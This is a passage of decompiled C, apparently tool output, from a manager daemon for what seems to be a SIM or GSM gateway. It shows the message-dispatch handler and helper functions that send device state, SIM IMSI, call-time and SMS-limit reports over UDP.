  piVar4 = param_2 + 2;
  if (local_d5 == '\x03') {
    local_da = (undefined2)*piVar4;
    local_c5 = *(undefined1 *)((int)param_2 + 10);
    local_d0 = param_2[3];
    local_cc = param_2[4];
    group_schedule_update(*param_1,local_da,local_c5,local_d0,local_cc,param_2 + 5);
    local_c4 = 5;
    while( true ) {
      if (local_c4 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x71,"send ack: %m");
      local_c4 = local_c4 + -1;
    }
    return;
  }
  if (local_d5 == 'Q') {
    local_da = (undefined2)*piVar4;
    local_bd = *(undefined1 *)((int)param_2 + 10);
    local_bc = param_2[3];
    group_schedule_ctl(*param_1,local_da,local_bd,local_bc);
    local_b8 = 5;
    while( true ) {
      if (local_b8 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x84,"send ack: %m");
      local_b8 = local_b8 + -1;
    }
    return;
  }
  if (local_d5 == '\x01') {
    local_e0 = *piVar4;
    local_da = (undefined2)param_2[3];
    local_d8 = *(undefined2 *)((int)param_2 + 0xe);
    local_b2 = (undefined1)param_2[4];
    local_b1 = *(undefined1 *)((int)param_2 + 0x12);
    local_f4 = param_2[5];
    local_f0 = param_2[6];
    local_ec = param_2[7];
    local_e8 = (uint)*(uint3 *)(param_2 + 8);
    local_a8 = param_2[9];
    if (-1 < local_a8) {
      local_a8 = local_a8 * 0x3c;
    }
    local_a4 = param_2[10];
    if (local_a4 < 1) {
      local_a4 = 1;
    }
    local_ac = (char)param_2[0xb];
    local_ab = *(char *)((int)param_2 + 0x2d);
    local_aa = *(char *)((int)param_2 + 0x2e);
    local_a9 = *(char *)((int)param_2 + 0x2f);
    local_a0 = param_2[0xc];
    local_b0 = param_2 + 0xd;
    dev_update(*param_1,local_e0,local_da,local_d8,0,local_b2,&local_f4,local_b1,local_a8,local_a4,
               (int)local_ac,(int)local_ab,(int)local_aa,(int)local_a9,local_a0,local_b0);
    local_9c = 5;
    while( true ) {
      if (local_9c < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0xc5,"send ack: %m");
      local_9c = local_9c + -1;
    }
    return;
  }
  if (local_d5 == '\x02') {
    local_e0 = *piVar4;
    local_da = (undefined2)param_2[3];
    local_95 = *(undefined1 *)((int)param_2 + 0xe);
    delete_dev(param_1,local_e0,local_95);
    local_94 = 5;
    while( true ) {
      if (local_94 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0xd3,"send ack: %m");
      local_94 = local_94 + -1;
    }
    return;
  }
  if (local_d5 == '(') {
    local_e0 = *piVar4;
    local_8d = (undefined1)param_2[3];
    dev_disable(*param_1,local_e0,local_8d,0);
    local_8c = 5;
    while( true ) {
      if (local_8c < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0xde,"send ack: %m");
      local_8c = local_8c + -1;
    }
    return;
  }
  if (local_d5 == ')') {
    local_e0 = *piVar4;
    local_85 = (undefined1)param_2[3];
    dev_disable(*param_1,local_e0,local_85,1);
    local_84 = 5;
    while( true ) {
      if (local_84 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0xea,"send ack: %m");
      local_84 = local_84 + -1;
    }
    return;
  }
  if (local_d5 == '2') {
    local_80 = *piVar4;
    local_7c = param_2[3];
    fixed_binding(*param_1,local_80,local_7c);
    local_78 = 5;
    while( true ) {
      if (local_78 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0xf5,"send ack: %m");
      local_78 = local_78 + -1;
    }
    return;
  }
  if (local_d5 == '\x06') {
    report_manager_state(param_1);
    return;
  }
  if (local_d5 == '\a') {
    local_e0 = *piVar4;
    local_71 = (undefined1)param_2[3];
    machine_reboot(param_1,local_e0,local_71);
    local_70 = 5;
    while( true ) {
      if (local_70 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x103,"send ack: %m");
      local_70 = local_70 + -1;
    }
    return;
  }
  if (local_d5 == '\b') {
    local_e0 = *piVar4;
    module_reboot(param_1,local_e0);
    local_6c = 5;
    while( true ) {
      if (local_6c < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x109,"send ack: %m");
      local_6c = local_6c + -1;
    }
    return;
  }
  if (local_d5 == 'G') {
    local_e0 = *piVar4;
    local_65 = (undefined1)param_2[3];
    dev_network_checking(*param_1,local_e0,local_65);
    local_64 = 5;
    while( true ) {
      if (local_64 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x113,"send ack: %m");
      local_64 = local_64 + -1;
    }
    return;
  }
  if (local_d5 == 'I') {
    local_e0 = *piVar4;
    dev_reset_call_limit(*param_1,local_e0,1);
    local_60 = 5;
    while( true ) {
      if (local_60 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x118,"send ack: %m");
      local_60 = local_60 + -1;
    }
    return;
  }
  if (local_d5 == 'S') {
    local_e0 = *piVar4;
    dev_reset_call_limit(*param_1,local_e0,0);
    local_5c = 5;
    while( true ) {
      if (local_5c < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x11d,"send ack: %m");
      local_5c = local_5c + -1;
    }
    return;
  }
  if (local_d5 == 'P') {
    local_e0 = *piVar4;
    sim_schedule_update(*param_1,local_e0,param_2 + 3);
    local_58 = 5;
    while( true ) {
      if (local_58 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x124,"send ack: %m");
      local_58 = local_58 + -1;
    }
    return;
  }
  if (local_d5 == 'Z') {
    local_54 = 5;
    local_e4 = 0x56781234;
    local_d5 = 0x5a;
    while( true ) {
      if (local_54 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x127,"send ack: %m");
      local_54 = local_54 + -1;
    }
    return;
  }
  if (local_d5 == 'J') {
    local_e0 = *piVar4;
    local_4d = (undefined1)param_2[3];
    dev_activing(*param_1,local_e0,local_4d);
    local_4c = 5;
    while( true ) {
      if (local_4c < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x131,"send ack: %m");
      local_4c = local_4c + -1;
    }
    return;
  }
  if (local_d5 == 'K') {
    local_e0 = *piVar4;
    local_104 = param_2[3];
    local_100 = param_2[4];
    local_fc = param_2[5];
    local_f8 = (uint)*(uint3 *)(param_2 + 6);
    local_48 = param_2 + 7;
    dev_imei_imsi(*param_1,local_e0,&local_104,local_48);
    local_44 = 5;
    while( true ) {
      if (local_44 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x141,"send ack: %m");
      local_44 = local_44 + -1;
    }
    return;
  }
  if (local_d5 == -0x7d) {
    local_40 = *piVar4;
    local_3c = param_2[3];
    local_38 = param_2[4];
    local_34 = param_2 + 5;
    cli_auto_dial(*param_1,local_3c,local_34,local_38);
    local_30 = 5;
    while( true ) {
      if (local_30 < 1) {
        return;
      }
      sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
      if (-1 < sVar2) break;
      dlog(0,"handle_manager_msg","manager.c",0x14e,"send ack: %m");
      local_30 = local_30 + -1;
    }
    return;
  }
  if (local_d5 != '\x16') {
    if (local_d5 != 'R') {
      return;
    }
    local_e0 = *piVar4;
    local_1c = datalist_first(*(undefined4 *)(*param_1 + 8));
    do {
      if (local_1c == 0) {
LAB_080500d9:
        local_14 = 5;
        while( true ) {
          if (local_14 < 1) {
            return;
          }
          sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]);
          if (-1 < sVar2) break;
          dlog(0,"handle_manager_msg","manager.c",0x16f,"send ack: %m");
          local_14 = local_14 + -1;
        }
        return;
      }
      local_18 = datalist_itdata(local_1c);
      if ((local_18 != 0) && (*(int *)(local_18 + 0x28) == local_e0)) {
        send_ctl_msg(local_18,0x52,param_2 + 3,4,1);
        goto LAB_080500d9;
      }
      local_1c = datalist_next(local_1c);
    } while( true );
  }
  local_e0 = *piVar4;
  local_114 = param_2[3];
  local_110 = param_2[4];
  local_10c = param_2[5];
  local_108 = (uint)*(uint3 *)(param_2 + 6);
  for (local_2c = datalist_first(*(undefined4 *)(*param_1 + 8)); local_2c != 0;
      local_2c = datalist_next(local_2c)) {
    local_24 = datalist_itdata(local_2c);
    if ((local_24 != 0) && (*(int *)(local_24 + 0x28) == local_e0)) {
      uVar3 = 0xffffffff;
      piVar4 = &local_114;
      goto code_r0x0804ff71;
    }
  }
  goto LAB_0804ffbd;
  while( true ) {
    uVar3 = uVar3 - 1;
    iVar1 = *piVar4;
    piVar4 = (int *)((int)piVar4 + 1);
    if ((char)iVar1 == '\0') break;
code_r0x0804ff71:
    if (uVar3 == 0) break;
  }
  send_ctl_msg(local_24,0x2b,&local_114,~uVar3 - 1,1);
LAB_0804ffbd:
  local_20 = 5;
  while ((0 < local_20 &&
         (sVar2 = sendto(param_1[1],local_d4,param_3,0x40,(sockaddr *)(param_1 + 3),param_1[7]),
         sVar2 < 0))) {
    dlog(0,"handle_manager_msg","manager.c",0x15f,"send ack: %m");
    local_20 = local_20 + -1;
  }
  return;
}



/* FUNCTION sim_schedule_update @ 08050164 */

void sim_schedule_update(int param_1,int param_2,char *param_3)

{
  int local_68;
  int local_64;
  int local_54;
  int local_48;
  int local_44;
  int local_40;
  int local_3c;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  int local_28;
  int local_24;
  char *local_20;
  undefined1 local_19;
  int local_18;
  int local_14;
  
  local_28 = 0;
  local_19 = 0;
  if (param_3 != (char *)0x0) {
    local_28 = get_dev(param_1,param_2,1);
    if (local_28 != 0) {
      dev_sch_destroy(local_28);
      local_20 = strchr(param_3,0x3b);
      while (local_20 != (char *)0x0) {
        sscanf(param_3,"%d)%d:%d-%d:%d,%d,%d,%d",&local_2c,&local_30,&local_34,&local_38,&local_3c,
               &local_40,&local_44,&local_48);
        sim_sch_add(local_28,local_2c,local_30,local_34,local_38,local_3c,local_40,local_44,local_48
                   );
        param_3 = local_20 + 1;
        local_20 = strchr(param_3,0x3b);
        local_19 = 1;
      }
      local_24 = get_sim_current_sch(local_28);
      if (local_24 == 0) {
        for (local_18 = datalist_first(*(undefined4 *)(param_1 + 4)); local_18 != 0;
            local_18 = datalist_next(local_18)) {
          local_14 = datalist_itdata(local_18);
          if ((*(int *)(local_14 + 0x28) == param_2) && (*(int *)(local_14 + 0x98) != 0)) {
            *(undefined4 *)(*(int *)(local_14 + 0x98) + 0x1c) = 0xffffffff;
            *(undefined4 *)(*(int *)(local_14 + 0x98) + 0x20) = 0xffffffff;
            *(undefined4 *)(*(int *)(local_14 + 0x98) + 0x28) = 0xffffffff;
          }
        }
        if (*(int *)(local_28 + 0x20) == -1) {
          local_54 = -1;
        }
        else {
          local_54 = *(int *)(local_28 + 0x20) / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(param_1 + 0x14),param_2,local_54,0xffffffff,0xffffffff,
                   (int)*(char *)(local_28 + 0x18),(int)*(char *)(local_28 + 0x19),
                   (int)*(char *)(local_28 + 0x1a));
        send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),param_2,*(undefined4 *)(local_28 + 0x28),
                           0xffffffff);
      }
      else {
        if (*(int *)(local_24 + 0x1c) == -1) {
          local_68 = -1;
        }
        else {
          local_68 = *(int *)(local_24 + 0x1c) / 0x3c;
        }
        if (*(int *)(local_28 + 0x20) == -1) {
          local_64 = -1;
        }
        else {
          local_64 = *(int *)(local_28 + 0x20) / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(param_1 + 0x14),param_2,local_64,local_68,
                   *(undefined4 *)(local_24 + 0x20),(int)*(char *)(local_28 + 0x18),
                   (int)*(char *)(local_28 + 0x19),(int)*(char *)(local_28 + 0x1a));
        send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),param_2,*(undefined4 *)(local_28 + 0x28),
                           *(undefined4 *)(local_24 + 0x28));
      }
      cli_update(param_1,param_2,1);
    }
  }
  return;
}



/* FUNCTION delete_dev @ 08050537 */

void delete_dev(undefined4 *param_1,undefined4 param_2,undefined1 param_3)

{
  int iVar1;
  
  iVar1 = get_dev(*param_1,param_2,param_3);
  if (iVar1 != 0) {
    dev_destroy(iVar1);
  }
  return;
}



/* FUNCTION manager_send_msg @ 08050573 */

void manager_send_msg(int param_1,undefined1 param_2)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_38;
  undefined1 local_34;
  undefined2 local_32;
  size_t local_18;
  int local_14;
  
  local_14 = 5;
  puVar3 = &local_38;
  for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  local_38 = 0x56781234;
  local_32 = 1;
  local_18 = 8;
  local_34 = param_2;
  while( true ) {
    if (local_14 < 1) {
      return;
    }
    sVar1 = sendto(*(int *)(param_1 + 4),&local_38,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                   *(socklen_t *)(param_1 + 0x1c));
    if (-1 < sVar1) break;
    dlog(0,"manager_send_msg","manager.c",0x1c2,"send msg: %m");
    local_14 = local_14 + -1;
  }
  return;
}



/* FUNCTION manager_keep_alive @ 08050658 */

void manager_keep_alive(int param_1)

{
  manager_send_msg(param_1,4);
  start_timer(*(undefined4 *)(param_1 + 8),0xffffffff);
  return;
}



/* FUNCTION manager_startup @ 08050689 */

void manager_startup(undefined4 param_1)

{
  manager_send_msg(param_1,5);
  return;
}



/* FUNCTION send_binding_info @ 080506a4 */

void send_binding_info(int param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  socklen_t __addr_len;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 local_38;
  undefined1 local_34;
  undefined2 local_32;
  undefined4 local_30;
  undefined4 local_2c;
  size_t local_18;
  int local_14;
  
  local_14 = 5;
  puVar3 = &local_38;
  for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  local_38 = 0x56781234;
  local_34 = 10;
  local_30 = param_3;
  local_2c = param_4;
  local_18 = 0x10;
  uVar4 = param_3;
  uVar5 = param_4;
  local_32 = param_2;
  dlog(0,"send_binding_info","manager.c",0x1ee,"binding gid=%d sim_id=%d, module_id=%d",param_2,
       param_3,param_4);
  for (; 0 < local_14; local_14 = local_14 + -1) {
    __addr_len = *(socklen_t *)(param_1 + 0x1c);
    sVar1 = sendto(*(int *)(param_1 + 4),&local_38,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                   __addr_len);
    if (-1 < sVar1) break;
    dlog(0,"send_binding_info","manager.c",0x1f1,"Send binding info: %m",__addr_len,uVar4,uVar5);
  }
  if (local_scheduler != 0) {
    set_binding_info(param_3,param_4);
  }
  return;
}



/* FUNCTION send_sys_state @ 08050802 */

void send_sys_state(int param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4,
                   byte *param_5)

{
  byte bVar1;
  ssize_t sVar2;
  uint uVar3;
  int iVar4;
  byte *pbVar5;
  byte *pbVar6;
  bool bVar7;
  bool bVar8;
  undefined4 local_9c;
  undefined1 local_98;
  undefined2 local_96;
  undefined4 local_94;
  undefined4 local_90;
  byte abStack_8c [112];
  size_t local_1c;
  uint local_18;
  int local_14;
  
  local_14 = 5;
  if ((param_5 != (byte *)0x0) && (param_1 != 0)) {
    uVar3 = 0xffffffff;
    pbVar5 = param_5;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      bVar1 = *pbVar5;
      pbVar5 = pbVar5 + 1;
    } while (bVar1 != 0);
    local_18 = ~uVar3 - 1;
    if (100 < (int)local_18) {
      local_18 = 100;
    }
    memset(&local_9c,0,0x80);
    local_9c = 0x56781234;
    local_98 = 0x5b;
    local_94 = param_3;
    local_90 = param_4;
    pbVar5 = param_5;
    pbVar6 = abStack_8c;
    for (uVar3 = local_18; uVar3 != 0; uVar3 = uVar3 - 1) {
      *pbVar6 = *pbVar5;
      pbVar5 = pbVar5 + 1;
      pbVar6 = pbVar6 + 1;
    }
    bVar7 = 0xffffffef < local_18;
    local_1c = local_18 + 0x10;
    bVar8 = local_1c == 0;
    iVar4 = 3;
    pbVar5 = param_5;
    pbVar6 = &DAT_0806a44c;
    do {
      if (iVar4 == 0) break;
      iVar4 = iVar4 + -1;
      bVar7 = *pbVar5 < *pbVar6;
      bVar8 = *pbVar5 == *pbVar6;
      pbVar5 = pbVar5 + 1;
      pbVar6 = pbVar6 + 1;
    } while (bVar8);
    local_96 = param_2;
    if ((!bVar7 && !bVar8) != bVar7) {
      dlog(0,"send_sys_state","manager.c",0x21b,"sys state gid=%d sim_id=%d, module_id=%d %s",
           param_2,param_3,param_4,param_5);
    }
    while ((0 < local_14 &&
           (sVar2 = sendto(*(int *)(param_1 + 4),&local_9c,local_1c,0x40,(sockaddr *)(param_1 + 0xc)
                           ,*(socklen_t *)(param_1 + 0x1c)), sVar2 < 0))) {
      dlog(0,"send_sys_state","manager.c",0x21e,"Send sysinfo info: %m");
      local_14 = local_14 + -1;
    }
  }
  return;
}



/* FUNCTION send_module_utils @ 08050a2d */

void send_module_utils(int param_1,undefined4 param_2,char *param_3,undefined1 param_4)

{
  char cVar1;
  ssize_t sVar2;
  uint uVar3;
  int iVar4;
  char *pcVar5;
  char *pcVar6;
  socklen_t __addr_len;
  undefined4 local_9c;
  undefined1 local_98;
  undefined4 local_94;
  char acStack_90 [116];
  size_t local_1c;
  int local_18;
  int local_14;
  
  local_14 = 5;
  if ((param_3 != (char *)0x0) && (param_1 != 0)) {
    uVar3 = 0xffffffff;
    pcVar5 = param_3;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar5;
      pcVar5 = pcVar5 + 1;
    } while (cVar1 != '\0');
    local_18 = ~uVar3 - 1;
    if (100 < local_18) {
      local_18 = 100;
    }
    memset(&local_9c,0,0x80);
    local_9c = 0x56781234;
    local_94 = param_2;
    pcVar5 = param_3;
    pcVar6 = acStack_90;
    for (iVar4 = local_18; iVar4 != 0; iVar4 = iVar4 + -1) {
      *pcVar6 = *pcVar5;
      pcVar5 = pcVar5 + 1;
      pcVar6 = pcVar6 + 1;
    }
    local_1c = local_18 + 0xc;
    local_98 = param_4;
    dlog(0,"send_module_utils","manager.c",0x241,"sys state mid=%d %s",param_2,param_3);
    for (; 0 < local_14; local_14 = local_14 + -1) {
      __addr_len = *(socklen_t *)(param_1 + 0x1c);
      sVar2 = sendto(*(int *)(param_1 + 4),&local_9c,local_1c,0x40,(sockaddr *)(param_1 + 0xc),
                     __addr_len);
      if (-1 < sVar2) {
        return;
      }
      dlog(0,"send_module_utils","manager.c",0x244,"Send binding info: %m",__addr_len,param_3);
    }
  }
  return;
}



/* FUNCTION send_sim_imsi @ 08050bcd */

void send_sim_imsi(int param_1,undefined4 param_2,char *param_3)

{
  char cVar1;
  ssize_t sVar2;
  uint uVar3;
  int iVar4;
  char *pcVar5;
  undefined4 local_9c;
  undefined1 local_98;
  undefined4 local_94;
  char acStack_90 [116];
  size_t local_1c;
  int local_18;
  int local_14;
  
  local_14 = 5;
  if ((param_3 != (char *)0x0) && (param_1 != 0)) {
    uVar3 = 0xffffffff;
    pcVar5 = param_3;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar5;
      pcVar5 = pcVar5 + 1;
    } while (cVar1 != '\0');
    local_18 = ~uVar3 - 1;
    if (100 < local_18) {
      local_18 = 100;
    }
    memset(&local_9c,0,0x80);
    local_9c = 0x56781234;
    local_98 = 0x5e;
    local_94 = param_2;
    pcVar5 = acStack_90;
    for (iVar4 = local_18; iVar4 != 0; iVar4 = iVar4 + -1) {
      *pcVar5 = *param_3;
      param_3 = param_3 + 1;
      pcVar5 = pcVar5 + 1;
    }
    local_1c = local_18 + 0xc;
    while ((0 < local_14 &&
           (sVar2 = sendto(*(int *)(param_1 + 4),&local_9c,local_1c,0x40,(sockaddr *)(param_1 + 0xc)
                           ,*(socklen_t *)(param_1 + 0x1c)), sVar2 < 0))) {
      dlog(0,"send_sim_imsi","manager.c",0x268,"Send binding info: %m");
      local_14 = local_14 + -1;
    }
  }
  return;
}



/* FUNCTION send_dev_state @ 08050d31 */

void send_dev_state(int param_1,undefined4 param_2,undefined1 param_3,undefined1 param_4)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_38;
  undefined1 local_34;
  undefined4 local_30;
  undefined1 local_2c;
  size_t local_18;
  int local_14;
  
  local_14 = 5;
  if (param_1 != 0) {
    puVar3 = &local_38;
    for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
    local_38 = 0x56781234;
    local_30 = param_2;
    local_18 = 0x10;
    local_34 = param_4;
    local_2c = param_3;
    for (; 0 < local_14; local_14 = local_14 + -1) {
      sVar1 = sendto(*(int *)(param_1 + 4),&local_38,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                     *(socklen_t *)(param_1 + 0x1c));
      if (-1 < sVar1) {
        return;
      }
      dlog(0,"send_dev_state","manager.c",0x28b,"Send dev state: %m");
    }
  }
  return;
}



/* FUNCTION send_dev_nettest_result @ 08050e33 */

void send_dev_nettest_result
               (int param_1,undefined4 param_2,undefined1 param_3,undefined1 param_4,
               undefined1 param_5,undefined1 param_6,undefined1 param_7,undefined1 param_8,
               undefined4 param_9)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_38;
  undefined1 local_34;
  undefined4 local_30;
  undefined1 local_2c;
  undefined1 local_2b;
  undefined1 local_2a;
  undefined1 local_29;
  undefined1 local_28;
  undefined1 local_27;
  undefined4 local_24;
  size_t local_18;
  int local_14;
  
  local_14 = 5;
  if (param_1 != 0) {
    puVar3 = &local_38;
    for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
    local_38 = 0x56781234;
    local_34 = 0x46;
    local_30 = param_2;
    local_24 = param_9;
    local_18 = 0x18;
    local_2c = param_3;
    local_2b = param_4;
    local_2a = param_5;
    local_29 = param_6;
    local_28 = param_7;
    local_27 = param_8;
    for (; 0 < local_14; local_14 = local_14 + -1) {
      sVar1 = sendto(*(int *)(param_1 + 4),&local_38,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                     *(socklen_t *)(param_1 + 0x1c));
      if (-1 < sVar1) {
        return;
      }
      dlog(0,"send_dev_nettest_result","manager.c",0x2ba,"Send dev state: %m");
    }
  }
  return;
}



/* FUNCTION send_dev_called_time @ 08050fa1 */

void send_dev_called_time
               (int param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
               undefined4 param_5,undefined4 param_6,undefined4 param_7,undefined4 param_8)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_58;
  undefined1 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  size_t local_18;
  int local_14;
  
  local_14 = 5;
  if (param_1 != 0) {
    puVar3 = &local_58;
    for (iVar2 = 0x10; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
    local_58 = 0x56781234;
    local_54 = 0x3c;
    local_50 = param_2;
    local_4c = param_3;
    local_48 = param_4;
    local_44 = param_5;
    local_40 = param_6;
    local_3c = param_7;
    local_38 = param_8;
    local_18 = 0x24;
    for (; 0 < local_14; local_14 = local_14 + -1) {
      sVar1 = sendto(*(int *)(param_1 + 4),&local_58,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                     *(socklen_t *)(param_1 + 0x1c));
      if (-1 < sVar1) {
        return;
      }
      dlog(0,"send_dev_called_time","manager.c",0x2e9,"Send dev state: %m");
    }
  }
  return;
}



/* FUNCTION send_dev_sms_limit @ 080510d4 */

void send_dev_sms_limit(int param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_58;
  undefined1 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  size_t local_18;
  int local_14;
  
  local_14 = 5;
  if (param_1 != 0) {
    puVar3 = &local_58;
    for (iVar2 = 0x10; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
    local_58 = 0x56781234;
    local_54 = 0x3d;
    local_50 = param_2;
    local_4c = param_3;
    local_48 = param_4;
    local_18 = 0x14;
    for (; 0 < local_14; local_14 = local_14 + -1) {
      sVar1 = sendto(*(int *)(param_1 + 4),&local_58,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                     *(socklen_t *)(param_1 + 0x1c));
      if (-1 < sVar1) {
        return;
      }
      dlog(0,"send_dev_sms_limit","manager.c",0x30f,"Send dev state: %m");
    }
  }
  return;
}



/* FUNCTION report_manager_state @ 080511d3 */

void report_manager_state(int *param_1)

{
  int iVar1;
  int iVar2;
  undefined4 local_20;
  undefined4 local_1c;
  int local_14;
  
  iVar1 = *param_1;
  for (local_14 = datalist_first(*(undefined4 *)(iVar1 + 8)); local_14 != 0;
      local_14 = datalist_next(local_14)) {
    iVar2 = datalist_itdata(local_14);
    if (*(char *)(iVar2 + 0x33) == '\x15') {
      local_20 = 0x15;
    }
    else {
      local_20 = 0x14;
    }
    send_dev_state(*(undefined4 *)(iVar1 + 0x14),*(undefined4 *)(iVar2 + 0x28),
                   *(undefined1 *)(iVar2 + 0x32),local_20);
    if (*(int *)(iVar2 + 0x60) != 0) {
      send_binding_info(*(undefined4 *)(iVar1 + 0x14),*(undefined2 *)(iVar2 + 0x2c),
                        *(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x28),*(undefined4 *)(iVar2 + 0x28)
                       );
    }
    if (*(int *)(iVar2 + 0x74) == 0x1f) {
      local_1c = 0x1f;
    }
    else {
      local_1c = 0x1e;
    }
    send_dev_state(*(undefined4 *)(iVar1 + 0x14),*(undefined4 *)(iVar2 + 0x28),
                   *(undefined1 *)(iVar2 + 0x32),local_1c);
  }
  for (local_14 = datalist_first(*(undefined4 *)(iVar1 + 4)); local_14 != 0;
      local_14 = datalist_next(local_14)) {
    iVar2 = datalist_itdata(local_14);
    send_dev_state(*(undefined4 *)(iVar1 + 0x14),*(undefined4 *)(iVar2 + 0x28),
                   *(undefined1 *)(iVar2 + 0x32),0xb);
  }
  return;
}



/* FUNCTION machine_reboot @ 08051354 */

void machine_reboot(int *param_1,uint param_2,char param_3)

{
  int iVar1;
  undefined4 local_1c;
  int local_c;
  
  if (param_3 == '\x01') {
    local_1c = *(undefined4 *)(*param_1 + 4);
  }
  else {
    local_1c = *(undefined4 *)(*param_1 + 8);
  }
  local_c = datalist_first(local_1c);
  while( true ) {
    if (local_c == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_c);
    if (*(uint *)(iVar1 + 0x28) / 100 == param_2) break;
    local_c = datalist_next(local_c);
  }
  dlog(0,"machine_reboot","manager.c",0x331,"cli %d machine reboot",*(undefined4 *)(iVar1 + 0x28));
  send_ctl_msg(iVar1,0x3c,0,0,1);
  cli_expiry(iVar1);
  return;
}



/* FUNCTION module_reboot @ 08051447 */

void module_reboot(int *param_1,int param_2)

{
  int iVar1;
  int local_c;
  
  local_c = datalist_first(*(undefined4 *)(*param_1 + 8));
